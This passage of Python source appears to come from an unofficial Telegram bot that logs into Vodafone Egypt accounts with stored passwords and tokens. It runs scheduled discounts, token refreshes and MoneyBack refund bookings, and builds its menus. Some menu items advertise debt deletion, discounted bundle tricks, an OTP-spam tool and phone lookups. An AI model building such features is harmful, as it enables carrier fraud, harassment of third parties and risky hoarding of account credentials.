                f"🎁 العرض: {offer.get('name', 'عرض فليكس')}\n\n"
                f"{result.get('message', '')}",
                InlineKeyboardMarkup([[InlineKeyboardButton(BACK_MAIN, callback_data="main_menu")]]),
            )
        except Exception as exc:  # noqa: BLE001
            logger.exception(f"scheduled discount failed {phone}: {exc}")
            update_discount_status(user_id, phone, "failed", str(exc)[:300])

        await asyncio.sleep(2)


# ==============================================================================
#  5.2  مهمة الساعة 00:05 — تثبيت الخصم التلقائي
# ==============================================================================
async def execute_fixed_discounts(app: Application) -> None:
    """تنفيذ الخصومات المثبّتة لأرقام المالك الساعة 00:05."""
    items = [d for d in list_fixed_discounts() if d.get("is_active")]
    if not items:
        return
    logger.info(f"🌙 00:05 — بدء تثبيت {len(items)} خصم")

    for item in items:
        phone = item["phone"]
        password = item.get("password") or ""
        if not password:
            continue
        try:
            result = await execute_fixed_discount(phone, password)
            update_fixed_discount_run(phone, bool(result.get("success")), result.get("message", ""))
            admin_log("FIXED_DISCOUNT", f"{mask_phone(phone)} => {result.get('message','')[:120]}")
        except Exception as exc:  # noqa: BLE001
            logger.exception(f"fixed discount failed {phone}: {exc}")
            update_fixed_discount_run(phone, False, str(exc))
        await asyncio.sleep(3)

    # إشعار المالك بالنتيجة
    report = "\n".join(
        f"• `{mask_phone(d['phone'])}` — {'✅' if d.get('is_active') else '⏹️'} "
        f"({d.get('execution_count', 0)}/{d.get('max_executions', 2)})"
        for d in list_fixed_discounts()
    )
    await _notify_user(
        app,
        OWNER_ID,
        f"🌙 *تقرير تثبيت الخصم 00:05*\n━━━━━━━━━━━━━━\n{report or 'مفيش أرقام مضافة.'}",
    )


# ==============================================================================
#  5.3  تجديد التوكنات (Zero-Logout)
# ==============================================================================
async def refresh_all_tokens(app: Application) -> None:
    """يمر على كل الأرقام المحفوظة ويجدّد التوكن اللي قرب يخلص."""
    rows: List[Dict[str, Any]] = []
    with get_db_connection() as conn:
        rows = [
            dict(r)
            for r in conn.execute(
                "SELECT user_id, number, expiry FROM saved_tokens"
            ).fetchall()
        ]

    refreshed = 0
    for row in rows:
        try:
            expiry = datetime.fromisoformat(row["expiry"])
        except Exception:
            continue
        if expiry - now_cairo() > timedelta(seconds=TOKEN_REFRESH_THRESHOLD * 2):
            continue

        user_id = int(row["user_id"])
        phone = row["number"]
        password = get_saved_password(user_id, phone)
        has_refresh = bool(get_saved_refresh_token(user_id, phone))
        if not password and not has_refresh:
            continue
        try:
            data = None
            if has_refresh:
                try:
                    data = await _refresh_with_refresh_token(user_id, phone)
                except Exception:
                    data = None
            if not data and password:
                data = await login_vodafone_full(phone, password, "main")
            if not data:
                continue
            token, new_expiry = data["access_token"], data["expiry"]
            save_token(
                user_id, phone, token, new_expiry,
                refresh_token=data.get("refresh_token", ""), source=data.get("source", "mobile"),
            )
            if _active_number(user_id) == phone:
                save_user(
                    user_id, phone, token, new_expiry,
                    refresh_token=data.get("refresh_token", ""), source=data.get("source", "mobile"),
                )
            refreshed += 1
        except Exception as exc:  # noqa: BLE001
            logger.warning(
                "[TOKEN_REFRESH] failed phone=%s error=%s",
                mask_phone(phone),
                str(exc)[:200],
            )
        await asyncio.sleep(1.5)

    if refreshed:
        admin_log("TOKEN_REFRESH", f"تم تجديد {refreshed} توكن")


# ==============================================================================
#  5.4  المهمة الساعية (تنظيف + إشعارات)
# ==============================================================================
async def hourly_maintenance(app: Application) -> None:
    """تنظيف كلمات المرور المنتهية وإشعار الاشتراكات القريبة من الانتهاء."""
    removed = purge_expired_passwords()
    if removed:
        logger.info(f"🧹 تم حذف {removed} كلمة مرور منتهية")

    now = now_cairo()
    for sub in list_subscriptions(active_only=True):
        try:
            expiry = datetime.fromisoformat(sub["expiry"])
        except Exception:
            continue
        remaining = expiry - now
        if timedelta(0) < remaining <= timedelta(hours=24) and sub.get("plan") != "trial":
            await _notify_user(
                app,
                int(sub["telegram_id"]),
                f"⏳ *تنبيه اشتراك*\nباقي في اشتراكك: *{human_duration(remaining)}*\n"
                f"جدّده عشان متوقفش الخدمة 💙",
            )
        elif remaining <= timedelta(0) and sub.get("status") == "active":
            with get_db_connection() as conn:
                conn.execute(
                    "UPDATE subscriptions SET status = 'expired' WHERE telegram_id = ?",
                    (sub["telegram_id"],),
                )
                conn.commit()


# ==============================================================================
#  5.5  حلقة الجدولة الرئيسية
# ==============================================================================
async def execute_moneyback_booking(booking: Dict[str, Any], app: Application) -> None:
    """تنفيذ حجز ماني باك مستحق (بعد ما اتحجز له صف EXECUTING)."""
    booking_id = str(booking.get("id") or "")
    user_id = int(booking.get("user_id") or 0)
    request_key = str(booking.get("request_key") or "")
    now_iso = now_cairo().isoformat(timespec="seconds")

    user = get_user(user_id)
    if not user:
        with _DBSession() as conn:
            conn.execute(
                "UPDATE moneyback_bookings SET status = 'CANCELLED', updated_at = ?, "
                "note = 'no active session' WHERE id = ? AND status = 'EXECUTING'",
                (now_iso, booking_id),
            )
        return

    # لو المستخدم بدّل الرقم بعد الحجز، منفّذش استرجاع على الحساب الغلط.
    if not _mb_same_msisdn(booking.get("msisdn"), user["phone"]):
        mb_set_request_status(
            user_id, request_key, MB_STATUS_ELIGIBLE, note="booking line mismatch"
        )
        with _DBSession() as conn:
            conn.execute(
                "UPDATE moneyback_bookings SET status = 'FAILED', updated_at = ?, "
                "note = 'msisdn changed before execution' WHERE id = ? AND status = 'EXECUTING'",
                (now_iso, booking_id),
            )
        await _notify_user(
            app,
            user_id,
            (
                "⚠️ *حجز MoneyBack متوقف*\n"
                "━━━━━━━━━━━━━━━━━━\n"
                f"🧾 الطلب: `{request_key}`\n"
                "الرقم الحالي مختلف عن رقم الحجز، فمتنفّذش أي استرجاع. "
                "ارجع للرقم صاحب الحجز أو احجز من جديد."
            ),
        )
        return

    # لو حصل استرجاع جديد بعد الحجز، القفل بيتمدّد: نأجّل الحجز بدل ما نبعته لفودافون وترفضه.
    cooldown = mb_refund_state(user_id, booking.get("msisdn") or "")
    if cooldown.get("active") and cooldown.get("next_at"):
        moved_to = (cooldown["next_at"] + timedelta(minutes=2)).replace(second=0, microsecond=0)
        with _DBSession() as conn:
            conn.execute(
                "UPDATE moneyback_bookings SET status = 'SCHEDULED', scheduled_at = ?, updated_at = ?, "
                "note = 'postponed due to 30-day cooldown' WHERE id = ? AND status = 'EXECUTING'",
                (moved_to.isoformat(timespec="minutes"), now_iso, booking_id),
            )
        await _notify_user(
            app,
            user_id,
            (
                "⏳ *تم تأجيل حجز MoneyBack*\n"
                "━━━━━━━━━━━━━━━━━━\n"
                f"🧾 الطلب: `{request_key}`\n"
                f"⛔ فيه استرجاع أحدث، وقفل الـ30 يوم لسه شغال.\n"
                f"📅 الحجز الجديد: *{mb_format_12h_ar(moved_to)}*"
            ),
        )
        return

    # لو مدة الاسترجاع (7 أيام) خلصت قبل التنفيذ، منبعتش طلب هيترفض من فودافون.
    booked_req = mb_get_request(user_id, request_key)
    window_deadline = mb_window_deadline(booked_req.get("event_date")) if booked_req else None
    if booked_req and (not window_deadline or now_cairo() > window_deadline):
        with _DBSession() as conn:
            conn.execute(
                "UPDATE moneyback_bookings SET status = 'FAILED', updated_at = ?, "
                "note = 'refund window expired before execution' "
                "WHERE id = ? AND status = 'EXECUTING'",
                (now_iso, booking_id),
            )
        mb_set_request_status(
            user_id, request_key, MB_STATUS_NOT_ELIGIBLE, note="refund window expired"
        )
        mb_audit(
            user_id,
            "BOOK_EXECUTE",
            request_key=request_key,
            booking_id=booking_id,
            status="EXPIRED",
            detail="refund window (7d) expired before scheduled execution",
        )
        await _notify_user(
            app,
            user_id,
            (
                "⌛ *انتهت مدة استرجاع الحجز*\n"
                "━━━━━━━━━━━━━━━━━━\n"
                f"🧾 الطلب: `{request_key}`\n"
                f"⏰ آخر موعد كان: *{window_deadline.strftime('%Y-%m-%d %H:%M') if window_deadline else '—'}*\n"
                f"ℹ️ فودافون بتسمح بالاسترجاع خلال {MB_REFUND_WINDOW_DAYS} أيام من تاريخ العملية."
            ),
        )
        return

    await ensure_fresh_token(user_id)
    result = await perform_moneyback_refund(
        user_id,
        request_key,
        idempotency_key=booking.get("idempotency_key") or f"MBBOOK-{booking_id}",
        allow_scheduled=True,
    )

    if result.get("success"):
        with _DBSession() as conn:
            conn.execute(
                "UPDATE moneyback_bookings SET status = 'EXECUTED', executed_at = ?, "
                "updated_at = ?, note = ? WHERE id = ? AND status = 'EXECUTING'",
                (now_iso, now_iso, str(result.get("state") or "")[:200], booking_id),
            )
        await _notify_user(
            app,
            user_id,
            (
                "💸 *تم تنفيذ حجز MoneyBack*\n"
                "━━━━━━━━━━━━━━━━━━\n"
                f"🧾 الطلب: `{request_key}`\n"
                f"💰 المبلغ: {fmt_money(booking.get('amount'))} ج.م"
            ),
        )
    else:
        # فشل التنفيذ: نرجّع الطلب مؤهل تاني عشان المستخدم يقدر يحجزه أو ينفذه يدوي.
        mb_set_request_status(user_id, request_key, MB_STATUS_ELIGIBLE, note="booking failed")
        with _DBSession() as conn:
            conn.execute(
                "UPDATE moneyback_bookings SET status = 'FAILED', updated_at = ?, note = ? "
                "WHERE id = ? AND status = 'EXECUTING'",
                (now_iso, str(result.get("message") or "")[:250], booking_id),
            )
        await _notify_user(
            app,
            user_id,
            (
                "⚠️ *فشل تنفيذ حجز MoneyBack*\n"
                "━━━━━━━━━━━━━━━━━━\n"
                f"🧾 الطلب: `{request_key}`\n"
                f"{result.get('message', '')}\n"
                "الطلب رجع مؤهل، وتقدر تحجزه من جديد."
            ),
        )


async def process_due_moneyback_bookings(app: Application) -> None:
    """تنفيذ الحجوزات اللي ميعادها حان (بتشتغل كل 30 ثانية)."""
    if SCHEDULER_STATE.get("mb_due_running") == "1":
        return
    SCHEDULER_STATE["mb_due_running"] = "1"
    try:
        due_now = now_cairo().replace(second=0, microsecond=0).isoformat(timespec="minutes")
        due: List[Dict[str, Any]] = []
        with _DBSession() as conn:
            rows = conn.execute(
                "SELECT * FROM moneyback_bookings "
                "WHERE status = 'SCHEDULED' AND scheduled_at <= ? "
                "ORDER BY scheduled_at ASC LIMIT 20",
                (due_now,),
            ).fetchall()
            for row in rows:
                claimed = conn.execute(
                    "UPDATE moneyback_bookings SET status = 'EXECUTING', updated_at = ? "
                    "WHERE id = ? AND status = 'SCHEDULED'",
                    (now_cairo().isoformat(timespec="seconds"), row["id"]),
                )
                if claimed.rowcount == 1:
                    claimed_row = dict(row)
                    claimed_row["status"] = "EXECUTING"
                    due.append(claimed_row)

        for booking in due:
            try:
                await execute_moneyback_booking(booking, app)
            except Exception as exc:  # noqa: BLE001
                logger.exception("[MONEYBACK] booking execution failed: %s", exc)
                mb_audit(
                    int(booking.get("user_id") or 0),
                    "SCHEDULED_EXECUTION",
                    request_key=str(booking.get("request_key") or ""),
                    booking_id=str(booking.get("id") or ""),
                    status="ERROR",
                    detail=str(exc)[:300],
                )
    except Exception as exc:  # noqa: BLE001
        logger.exception(f"process_due_moneyback_bookings error: {exc}")
    finally:
        SCHEDULER_STATE.pop("mb_due_running", None)


async def scheduler_loop(app: Application) -> None:
    """حلقة تعمل كل 30 ثانية وتنفّذ المهام في أوقاتها."""
    await asyncio.sleep(5)
    logger.info("🕒 بدء محرك الجدولة")

    while True:
        try:
            now = now_cairo()
            today = now.strftime("%Y-%m-%d")

            # 12:01 — خصومات فليكس المحجوزة
            if now.hour == 12 and now.minute == 1 and SCHEDULER_STATE["last_1201_date"] != today:
                SCHEDULER_STATE["last_1201_date"] = today
                asyncio.create_task(execute_scheduled_discounts(app))

            # 00:05 — تثبيت الخصم
            if now.hour == 0 and now.minute == 5 and SCHEDULER_STATE["last_0005_date"] != today:
                SCHEDULER_STATE["last_0005_date"] = today
                asyncio.create_task(execute_fixed_discounts(app))

            # حجوزات MoneyBack المستحقة: فحص كل 30 ثانية مع قفل ضد التداخل.
            if SCHEDULER_STATE.get("mb_due_running") != "1":
                asyncio.create_task(process_due_moneyback_bookings(app))

            # تجديد التوكنات كل 10 دقائق: التوكن عمره ~15 دقيقة، والتجديد بيبدأ
            # قبل الانتهاء بـ5 دقائق، فكده مفيش فجوة توكن منتهي بين دورات الجدولة.
            if now.minute % 10 == 0:
                key = f"tokens_{now.strftime('%Y%m%d%H')}_{now.minute}"
                if SCHEDULER_STATE.get(key) != "1":
                    SCHEDULER_STATE[key] = "1"
                    asyncio.create_task(refresh_all_tokens(app))

            # المهمة الساعية
            if now.minute == 0 and SCHEDULER_STATE["last_hourly"] != f"{today}-{now.hour}":
                SCHEDULER_STATE["last_hourly"] = f"{today}-{now.hour}"
                asyncio.create_task(hourly_maintenance(app))

        except Exception as exc:  # noqa: BLE001
            logger.exception(f"scheduler_loop error: {exc}")

        await asyncio.sleep(30)


# ==============================================================================
#  القسم 6 : الواجهة والقوائم (UI — Single Screen SPA)
# ==============================================================================
"""
كل التنقل بيتم بتعديل نفس الرسالة (edit_message_text) — شاشة واحدة.
رسائل المستخدم النصية بتتمسح تلقائياً للحفاظ على نظافة الشاشة.
"""


# ==============================================================================
#  6.1  أدوات العرض
# ==============================================================================
def render(text: str) -> str:
    """تحويل Markdown مبسّط إلى HTML آمن لتليجرام."""
    text = html.escape(str(text or ""), quote=False)
    text = re.sub(r"\*(.+?)\*", r"<b>\1</b>", text, flags=re.S)
    text = re.sub(r"`(.+?)`", r"<code>\1</code>", text, flags=re.S)
    return text


async def send_message(
    update: Update,
    user_id: int,
    text: str,
    markup: Optional[InlineKeyboardMarkup] = None,
    *,
    parse_mode: Optional[str] = ParseMode.HTML,
) -> None:
    """يرسل أو يعدّل الرسالة (SPA) مع fallback آمن."""
    text = safe_truncate(text)
    rendered = render(text) if parse_mode == ParseMode.HTML else text
    # لو وسوم التنسيق كبّرت الرسالة فوق حد تليجرام، نرسلها نص عادي مقتطع بدل ما تتفشل
    if _tg_units(rendered) > 4090:
        parse_mode = None
        rendered = safe_truncate(text, 4000)

    if update.callback_query:
        try:
            await update.callback_query.edit_message_text(
                rendered, reply_markup=markup, parse_mode=parse_mode,
                disable_web_page_preview=True,
            )
            return
        except BadRequest as exc:
            if "Message is not modified" in str(exc):
                return
            # لو التعديل فشل (رسالة قديمة/محذوفة) نرسل رسالة جديدة
        except Exception:
            pass
        try:
            await update.callback_query.message.reply_text(
                rendered, reply_markup=markup, parse_mode=parse_mode,
                disable_web_page_preview=True,
            )
            return
        except Exception:
            pass

    if update.message:
        try:
            await update.message.reply_text(
                rendered, reply_markup=markup, parse_mode=parse_mode,
                disable_web_page_preview=True,
            )
            return
        except Exception:
            pass

    # fallback أخير: بدون parse_mode
    try:
        await update.effective_chat.send_message(text, reply_markup=markup)
    except Exception as exc:  # noqa: BLE001
        logger.warning(f"send_message failed for {user_id}: {exc}")


async def send_plain(
    update: Update, user_id: int, text: str, markup: Optional[InlineKeyboardMarkup] = None
) -> None:
    await send_message(update, user_id, text, markup, parse_mode=None)


async def safe_delete_message(message: Any) -> None:
    """حذف رسالة المستخدم للحفاظ على الشاشة نظيفة."""
    try:
        await message.delete()
    except Exception:
        pass


_ANSWERED_CALLBACK_IDS: set = set()


async def answer_callback(update: Update, text: str = "", alert: bool = False) -> None:
    """الإجابة على الـ callback مرة واحدة فقط (تليجرام بيرفض الإجابة مرتين)."""
    query = update.callback_query
    if not query:
        return
    qid = id(query)
    if qid in _ANSWERED_CALLBACK_IDS:
        return
    _ANSWERED_CALLBACK_IDS.add(qid)
    try:
        await query.answer(text=text, show_alert=alert)
    except Exception:
        pass


async def _auto_answer_callback(update: Update) -> None:
    """يقفل سبينر الزر تلقائياً بعد فترة قصيرة لو العملية طويلة — من غير ما يمنع رسائل alert السريعة."""
    try:
        await asyncio.sleep(0.5)
        await answer_callback(update, "")
    except Exception:
        pass


async def typing(update: Update) -> None:
    try:
        await update.effective_chat.send_action(ChatAction.TYPING)
    except Exception:
        pass


# ==============================================================================
#  6.2  أزرار ديناميكية (تحترم إعدادات الأدمن)
# ==============================================================================
def ui_btn(item_key: str, label: str, callback: str) -> Optional[InlineKeyboardButton]:
    """يبني زرار حسب حالة الواجهة (on / off / soon)."""
    mode = get_ui_mode(item_key)
    if mode == UI_MODE_OFF:
        return None
    real_label = get_ui_label(item_key, label)
    if mode == UI_MODE_SOON:
        return InlineKeyboardButton(f"{real_label} ⏳", callback_data=f"ui_soon:{item_key}")
    return InlineKeyboardButton(real_label, callback_data=callback)


def build_rows(rows: List[List[Optional[InlineKeyboardButton]]]) -> List[List[InlineKeyboardButton]]:
    """يشيل الأزرار المخفية والصفوف الفاضية."""
    result: List[List[InlineKeyboardButton]] = []
    for row in rows:
        clean = [b for b in row if b is not None]
        if clean:
            result.append(clean)
    return result


def back_button(callback: str = "main_menu", label: str = BACK_MAIN) -> InlineKeyboardButton:
    return InlineKeyboardButton(label, callback_data=callback)


def cancel_button() -> InlineKeyboardButton:
    return InlineKeyboardButton("❌ إلغاء", callback_data="cancel_action")


# ==============================================================================
#  6.3  لوحة التحكم (الهيدر)
# ==============================================================================
async def get_dashboard_cached(user_id: int, force: bool = False) -> Optional[Dict[str, Any]]:
    """بيانات الهيدر مع كاش 60 ثانية لتقليل الضغط على فودافون."""
    cached = ctx_get(user_id, "dash")
    if cached and not force and (time.time() - cached[0]) < 60:
        return cached[1]

    user = get_user(user_id)
    if not user:
        return None
    try:
        data = await get_dashboard_data(user["access_token"], user["phone"])
    except Exception as exc:  # noqa: BLE001
        logger.debug(f"dashboard failed: {exc}")
        data = {"success": False}

    data = data or {}
    data["name"] = data.get("name") or user.get("account_name") or "صديقي"
    data["phone"] = user["phone"]
    ctx_set(user_id, "dash", (time.time(), data))
    return data


def subscription_status_line(user_id: int) -> str:
    """سطر حالة الاشتراك/التجربة/الوضع المجاني في الهيدر."""
    if is_admin(user_id):
        return "👑 *صلاحية:* إدارة — كل المميزات مفتوحة"
    sub = get_subscription(user_id)
    if sub and sub.get("status") == "paused":
        return "⏸️ *الاشتراك:* موقوف مؤقتاً (المتبقي محفوظ)"
    if sub:
        try:
            expiry = datetime.fromisoformat(sub["expiry"])
        except Exception:
            expiry = None
        if expiry and expiry > now_cairo():
            left = human_duration(expiry - now_cairo())
            plan = "🎁 تجربة" if sub.get("plan") == "trial" else "💎 اشتراك"
            return f"{plan}: *باقي {left}*"
        return "🔴 *الاشتراك:* منتهي — جدّده من «اشتراكي»"
    if is_free_mode():
        return "🆓 *الوضع:* مجاني للجميع"
    return "🔒 *الاشتراك:* مطلوب"




def format_dashboard(data: Optional[Dict[str, Any]], user_id: int) -> str:
    """Vodafone Ultra - Premium Dashboard."""

    level = get_level(user_id)

    level_badge = {
        "owner": "👑 المالك",
        "admin": "🛡️ أدمن",
        "vip": "💎 VIP",
        "user": "👤 مستخدم",
    }.get(level, "👤 مستخدم")

    if not data:
        return (
            "⚡ *VODAFONE ULTRA* ⚡\n"
            "━━━━━━━━━━━━━━━━━━\n\n"
            "🔐 *مرحباً بك في النظام*\n"
            "سجّل الدخول للاستمتاع بالخدمات.\n\n"
            "🚀 اختر تسجيل الدخول للمتابعة."
        )

    # تحويل رقم النظام إلى اسمه
    system_id = str(data.get("system") or "").strip()

    system_names = {
        "523": "فليكس 300",
    }

    system_name = system_names.get(
        system_id,
        system_id if system_id else "غير محدد"
    )

    # بيانات الحساب
    name = str(data.get("name") or "صديقي")[:24]
    phone = data.get("phone") or "غير متاح"

    balance_value = data.get("balance")
    flex_value = data.get("flex")

    balance = (
        f"{fmt_money(balance_value)} جنيه"
        if balance_value is not None else "غير متاح"
    )

    flex = (
        f"{fmt_money(flex_value)} فليكس"
        if flex_value is not None else "غير متاح"
    )

    renewal = data.get("renewal") or "غير متاح"

    subscription = subscription_status_line(user_id)

    loyalty_points = data.get("loyalty_points")
    loyalty_egp = data.get("loyalty_egp")
    if loyalty_points is not None:
        points_line = f"🎁 نقاط فودافون: *{fmt_money(loyalty_points)}*"
        if loyalty_egp is not None:
            points_line += f" (≈ {fmt_money(loyalty_egp)} ج.م)"
    else:
        points_line = ""

    flex_line = ""
    total_flex = data.get("total_flex")
    if total_flex is not None and flex_value is not None:
        try:
            total_num = float(str(total_flex).replace(",", ""))
            flex_num = float(flex_value)
            if total_num > 0:
                used_pct = max(0.0, min(100.0, (1.0 - flex_num / total_num) * 100.0))
                flex_line = f"   {progress_bar(used_pct)}"
        except Exception:
            flex_line = ""

    extras: List[str] = []
    if data.get("flexawaya") is not None:
        extras.append(f"🌀 فليكساوية: *{fmt_money(data['flexawaya'])}*")
    if data.get("next_cycle_quota") is not None:
        extras.append(f"⏭️ فليكس الدورة الجاية: *{fmt_money(data['next_cycle_quota'])}*")
    if data.get("family_mins") is not None:
        extras.append(f"📞 دقائق العيلة: *{fmt_money(data['family_mins'])}*")
    extras_line = ("\n".join(extras) + "\n") if extras else ""

    return (
        "⚡ *VODAFONE ULTRA* ⚡\n"
        "      PREMIUM DASHBOARD\n"
        "━━━━━━━━━━━━━━━━━━━\n\n"
        "👤 *بيانات العميل*\n"
        "الاسم: *{name}*\n"
        "رقم الهاتف: `{phone}`\n"
        "النظام: *{system}*\n\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "💳 *تفاصيل الحساب*\n\n"
        "💰 الرصيد: *{balance}*\n"
        "📊 الفليكسات: *{flex}*\n"
        "{flex_line}\n"
        "🔄 التجديد: *{renewal}*\n"
        "{extras_line}"
        "{points_line}\n\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "🛡️ *الحماية والعضوية*\n\n"
        "حالة الحماية: *ACTIVE 🟢*\n"
        "حالة الاشتراك:\n"
        "{subscription}\n\n"
        "🎖️ مستوى العضوية: *{level}*\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "✨ *تم تسجيل الدخول بنجاح*\n"
        "أهلاً بك في نظام Vodafone Ultra.\n\n"
        "اختر الخدمة المطلوبة من القائمة بالأسفل 👇"
    ).format(
        name=name,
        phone=phone,
        system=system_name,
        balance=balance,
        flex=flex,
        flex_line=flex_line,
        renewal=renewal,
        extras_line=extras_line,
        points_line=points_line,
        subscription=subscription,
        level=level_badge
    )


# ==============================================================================
#  6.4  القائمة الرئيسية
# ==============================================================================
def build_main_menu(user_id: int) -> InlineKeyboardMarkup:
    rows: List[List[Optional[InlineKeyboardButton]]] = [
        [
            ui_btn("sec:packages", " الباقات والعروض 🎁", "sec_packages"),
            ui_btn("sec:system", " تحويل النظام 🔄", "sec_system"),
        ],
        [
            ui_btn("sec:family", " اداره العيله 👨‍👩‍👧‍👦", "sec_family"),
            ui_btn("sec:internet", " باقات الإنترنت 🌐", "sec_internet"),
        ],
        [
            ui_btn("sec:line", " الخط والرصيد ⚙️", "sec_line"),
            ui_btn("sec:tools", " أدوات إضافية 🛠️", "sec_tools"),
        ],
        [
            ui_btn("sec:account", " الحساب والاشتراك 🔐", "sec_account"),
            ui_btn("sec:profile", " الملف الشخصي 👤", "sec_profile"),
        ],
    ]

    # تبديل/إضافة الحسابات بضغطة سريعة من غير الدخول لقسم الحساب
    saved_numbers = get_saved_numbers(user_id)
    if saved_numbers:
        rows.append([
            InlineKeyboardButton("🔄 تبديل الحساب", callback_data="acc_numbers"),
            InlineKeyboardButton("➕ إضافة حساب", callback_data="acc_login"),
        ])
    else:
        rows.append([InlineKeyboardButton("➕ إضافة حساب", callback_data="acc_login")])

    if is_admin(user_id):
        rows.append([InlineKeyboardButton("👑 لوحة تحكم الإدارة 👑", callback_data="admin_panel")])

    rows.append(
        [
            InlineKeyboardButton(" تحديث 🔄", callback_data="refresh_dashboard"),
            InlineKeyboardButton(" عن البوت ℹ️", callback_data="about_bot"),
        ]
    )
    return InlineKeyboardMarkup(build_rows(rows))


async def show_main_menu(update: Update, user_id: int, force: bool = False) -> None:
    """الشاشة الرئيسية (SPA)."""
    # لو الجلسة قربت تخلص بنجدّدها في الخلفية قبل ما نجيب بيانات الهيدر
    if get_user(user_id):
        await ensure_fresh_token(user_id)
    data = await get_dashboard_cached(user_id, force=force)
    await send_message(update, user_id, format_dashboard(data, user_id), build_main_menu(user_id))


# ==============================================================================
#  6.5  قوائم الأقسام
# ==============================================================================
def build_packages_menu() -> InlineKeyboardMarkup:
    rows: List[List[Optional[InlineKeyboardButton]]] = [
        [
            ui_btn("btn:pkg_flex_2021", "🧬 فليكس 2021", "pkg_flex_2021"),
            ui_btn("btn:pkg_flex_2024", "🧬 فليكس 2024", "pkg_flex_2024"),
        ],
        [
            ui_btn("btn:pkg_discount", "⚡ خصم فليكس فوري", "pkg_discount"),
            ui_btn("btn:pkg_discount_book", "⏰ حجز خصم 12:01", "pkg_discount_book"),
        ],
        [
            ui_btn("btn:pkg_flex260", "💥 فليكس 260 بـ 20", "pkg_flex260"),
            ui_btn("btn:pkg_flex21000", "🚀 فليكس 21000", "pkg_flex21000"),
        ],
        [
            ui_btn("btn:pkg_note", "📝 قرض باقات (Note)", "pkg_note"),
            ui_btn("btn:pkg_note15", "📝 نوت فليكس 15", "pkg_note15"),
        ],
        [
            ui_btn("btn:pkg_riha", "😌 ريح بالك", "pkg_riha"),
            ui_btn("btn:pkg_365", "🎯 عروض 365", "pkg_365"),
        ],
        [
            ui_btn("btn:pkg_dsl_discount", "🌐 خصم راوتر VF DSL", "pkg_dsl_discount"),
            ui_btn("btn:pkg_gifts", "🎀 هدايا البوت", "pkg_gifts"),
        ],
        [
            ui_btn("btn:pkg_autorenew", "♻️ تجديد تلقائي", "pkg_autorenew"),
            ui_btn("btn:pkg_rollover", "➕ تزويد يومين", "pkg_rollover"),
        ],
        [back_button()],
    ]
    return InlineKeyboardMarkup(build_rows(rows))


def build_system_menu() -> InlineKeyboardMarkup:
    rows: List[List[Optional[InlineKeyboardButton]]] = [
        [
            ui_btn("btn:sys_normal14", "🔁 تحويل 14 قرش (عادي)", "sys_normal14"),
            ui_btn("btn:sys_slow14", "🔐 تحويل 14 قرش (slowAES)", "sys_slow14"),
        ],
        [ui_btn("btn:sys_debt21000", "🧹 حذف مديونية فليكس 21000", "sys_debt21000")],
        [back_button()],
    ]
    return InlineKeyboardMarkup(build_rows(rows))


def build_family_menu() -> InlineKeyboardMarkup:
    rows = [
        [
            ui_btn("btn:fam_dashboard", "📊 لوحة العيلة", "fam_dashboard"),
            ui_btn("btn:fam_invite", "➕ دعوة عضو", "fam_invite"),
        ],
        [
            ui_btn("btn:fam_flying", "🚀 الطيران المتقدم (VIP)", "fam_flying"),
            ui_btn("btn:fam_accept", "✅ قبول دعوة", "fam_accept"),
        ],
        [
            ui_btn("btn:fam_cancel", "❌ إلغاء دعوة", "fam_cancel"),
            ui_btn("btn:fam_remove", "🗑️ حذف عضو", "fam_remove"),
        ],
        [
            ui_btn("btn:fam_quota", "📈 تعديل نسبة عضو", "fam_quota"),
            ui_btn("btn:fam_add2days", "➕ تزويد يومين", "fam_add2days"),
        ],
        [ui_btn("btn:fam_catalog", "🏷️ كتالوج باقات العيلة", "fam_catalog")],
        [back_button()],
    ]
    return InlineKeyboardMarkup(build_rows(rows))


def build_internet_menu() -> InlineKeyboardMarkup:
    rows = [
        [
            ui_btn("btn:net_plus", "➕ باقات Plus", "net_plus"),
            ui_btn("btn:net_extreme", "⚡ باقات Extreme", "net_extreme"),
        ],
        [
            ui_btn("btn:net_apps", "📱 باقات التطبيقات", "net_apps"),
            ui_btn("btn:net_mi", "🎁 MI الشهر التاني", "net_mi"),
        ],
        [
            ui_btn("btn:net_usage", "📊 تقرير الاستهلاك", "net_usage"),
            ui_btn("btn:net_existing", "📦 باقاتك الحالية", "net_existing"),
        ],
        [ui_btn("btn:net_cancel", "❌ إلغاء باقة نشطة", "net_cancel")],
        [back_button()],
    ]
    return InlineKeyboardMarkup(build_rows(rows))


def build_line_menu() -> InlineKeyboardMarkup:
    rows = [
        [
            ui_btn("btn:line_report", "📋 التقرير الشامل", "line_report"),
            ui_btn("btn:line_info", "ℹ️ معلومات الخط", "line_info"),
        ],
        [
            ui_btn("btn:line_balance", "🧾 تفاصيل الرصيد", "line_balance"),
            ui_btn("btn:line_flexprofile", "🧬 بروفايل الفليكس", "line_flexprofile"),
        ],
        [
            ui_btn("btn:line_insights", "🧠 المستشار الذكي (تحليل وتوصيات)", "line_insights"),
        ],
        [
            ui_btn("btn:line_loyalty", "🎁 نقاط فودافون", "line_loyalty"),
            ui_btn("btn:line_subs", "📦 اشتراكاتك", "line_subs"),
        ],
        [
            ui_btn("btn:line_due", "💳 الرصيد المستحق", "line_due"),
            ui_btn("btn:line_moneyback", "💸 MoneyBack", "line_moneyback"),
        ],
        [
            ui_btn("btn:line_transfer", "➡️ تحويل رصيد", "line_transfer"),
            ui_btn("btn:line_flextransfer", "📤 تحويل فليكس", "line_flextransfer"),
        ],
        [
            ui_btn("btn:line_recharge", "🔋 شحن كارت", "line_recharge"),
            ui_btn("btn:line_fakka", "🎫 كروت فكة/مارد", "line_fakka"),
        ],
        [
            ui_btn("btn:line_calls", "📞 سجل المكالمات", "line_calls"),
            ui_btn("btn:line_pass", "🔑 تغيير الباسورد", "line_pass"),
        ],
        [ui_btn("btn:line_stop", "⛔ إيقاف الخط", "line_stop")],
        [back_button()],
    ]
    return InlineKeyboardMarkup(build_rows(rows))


def build_tools_menu() -> InlineKeyboardMarkup:
    rows = [
        [
            ui_btn("btn:tool_chat", "💬 شات خدمة العملاء", "tool_chat"),
            ui_btn("btn:tool_truecaller", "🔍 تروكولر", "tool_truecaller"),
        ],
        [
            ui_btn("btn:tool_wallet", "👛 فحص كاش", "tool_wallet"),
            ui_btn("btn:tool_spam", "📨 رسائل OTP", "tool_spam"),
        ],
        [ui_btn("btn:tool_verification", "🔐 مكالمات توثيقية", "tool_verification")],
        [back_button()],
    ]
    return InlineKeyboardMarkup(build_rows(rows))


def build_account_menu(user_id: int) -> InlineKeyboardMarkup:
    rows = [
        [
